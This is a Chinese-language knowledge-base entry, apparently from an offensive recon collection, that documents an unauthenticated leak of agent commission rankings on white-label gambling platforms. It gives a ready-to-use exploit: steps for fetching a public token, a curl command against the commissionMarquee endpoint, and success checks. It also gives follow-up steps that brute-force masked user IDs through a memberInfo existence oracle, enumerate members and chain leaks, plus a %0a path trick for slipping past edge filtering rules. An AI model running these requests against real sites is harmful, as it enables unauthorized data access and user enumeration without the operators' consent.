# WG-lobby 系白标资金盘 /hall/api/agent/promote/commissionMarquee 未授权读取全站代理佣金榜

> 同族条目区分（避免重复劳动）：
> - kb 573 `sitecode3316-hall-currency-usdt-gate-bypass-member-pii-agent`：/agent/promote/config/sensitiveData 代理**配置**（密文）
> - 本条：/agent/promote/commissionMarquee 代理**佣金榜**（明文，含真实金额与 userIdx）
> 两者同一父路径、不同端点、不同响应形态，不要混为一谈。

## 一、适用面

WG-lobby 系白标资金盘/赌场 `/hall/api/**` 网关：siteCode 按白标隔离、前端 rolldown+Vite、
业务接口普遍 AES-CBC 信封；但 `agent/promote/**` 报表面是 `crypto:false` 例外，
明文进出、只认站点头 + 公开 staticToken。同套系统通常只换 siteCode 与落地域名，接口形态一致。

## 二、前置条件

1. `/hall` 前缀可达（源站 IP 直连，或解析到同 IP 的落地域名）。
2. 请求头 `siteCode: <租户号>`、`currency: <该租户启用币种>`（缺/换币种会回 410099 / currency closed）。
3. `token: <staticToken>` —— 匿名 `getSysInfo` 返回的游客 token，平台级公开，非用户凭据；
   也可直接在落地站前端 bundle 里 grep 到。
4. 不需要注册、不需要登录会话、不需要 `x-object-id`/device/签名，也不需要 AES 信封。

## 三、复现步骤

### 1) 取公开 staticToken

```http
GET /hall/api/gohal/getSysInfo?os_type=4&now=1 HTTP/1.1
Host: <TARGET>
siteCode: <租户号>
currency: USDT
domain: <落地域名>
```

取响应 `data.token`。

### 2) 打佣金榜（一条命令即可）

```bash
curl -sk --noproxy '*' --http1.1 \
  -X POST 'https://<TARGET>/hall/api/agent/promote/commissionMarquee' \
  -H 'siteCode: <租户号>' \
  -H 'currency: USDT' \
  -H 'x-version: 9' \
  -H "token: <STATIC_TOKEN>" \
  -H 'Content-Type: text/plain' \
  --data '{}'
```

### 3) 响应样本（租户 101，200 / 1280B，20 条）

```json
{"code":1,"msg":"返回成功","data":[
  {"userIdx":"12****098","commission":15461.7,"agentLevel":11},
  {"userIdx":"26****799","commission":1799.3,"agentLevel":13}
]}
```

租户 3316 同端点每条额外回 `avatar` 字段（2432B）。

### 4) 业务层可达性对照（排除「统一拦截层伪造 200」）

```http
POST /hall/api/agent/promote/report/memberInfo HTTP/1.1
Host: <TARGET>
siteCode: <租户号>
currency: USDT
x-version: 9
token: <STATIC_TOKEN>

{"userIdx":1}
```

对不存在的 userIdx 返回 200 / 768B 空壳
`{"code":1,"data":{"userIdx":0,"userName":"",...}}`（而非 401 / 统一拒绝），
说明后端业务层真实可达，第 2 步拿到的是真数据。

## 四、判据

| 现象 | 结论 |
|---|---|
| 200 + `code:1` + `data` 为数组，元素含 userIdx/commission/agentLevel | 未授权读取成立 |
| 单次 20 条（分页），金额为真实浮点（最大见过 15461.7） | 非占位假数据 |
| 同请求换租户 siteCode 仍出 20 条 | 站点级泄露，非个人视图 |
| memberInfo 对不存在 userIdx 回 768B 空壳 | 业务层可达，排除边缘伪造 200 |
| 响应是 base64 密文 | 打到了需要 AES 信封的兄弟路由，本路由应为明文 |
| 返回 HTML / SPA 外壳 | 命中代理页/nginx 兜底：加 `--noproxy '*'`，核对 Host/SNI |

## 五、泄露价值与后续用法

1. **规模/体量测算**：佣金值 + agentLevel 分布可直接估算平台真实代理层数与佣金支出量级。
2. **存在性 oracle 的键空间**：userIdx 形如 `12****098`，中间 4 位打码 → 每个条目
   仅 10^4 个候选，喂给 `/agent/promote/report/memberInfo` 即可判定哪些 userIdx 真实存在，
   再由存在者向会员接口扩散枚举（注意限速）。
3. 与 kb 573 / kb 561 的代理配置、支付通道信息合并，可拼出「代理 → 资金通道 → 出金地址」链路图。

## 六、常见失败原因

1. 漏 `currency` 或用了非该租户结算币种 → 410099 / currency closed，易误判成「已修复」。
2. 把 `token` 当成用户会话 token 去自注册/登录，实际只要公开 staticToken 就够。
3. 走系统代理 → 拿到代理页造成假 200（最常见误判）；务必 `--noproxy '*'` / `trust_env=False`。
4. 给 body 套 AES 信封 → 该路由 `crypto:false`，套了信封反而不出数。
5. `Content-Type: application/json` 也行，但部分边缘规则对 POST+精确路径敏感，可用 `text/plain` 或路径尾部 `%0a` 绕过（见 kb 636）。
6. 分页参数不是必需：不带任何参数即回首页 20 条，别因为没有 page 参数就认为接口不通。

## 七、边界

- 本条是**只读信息泄露**（low）：不含手机号/地址/密码，userIdx 已部分打码；
  不能直接动资金，价值在情报与 oracle。
- 未验证该端点是否有写操作（如改佣金比例），不要据此推断后台可写。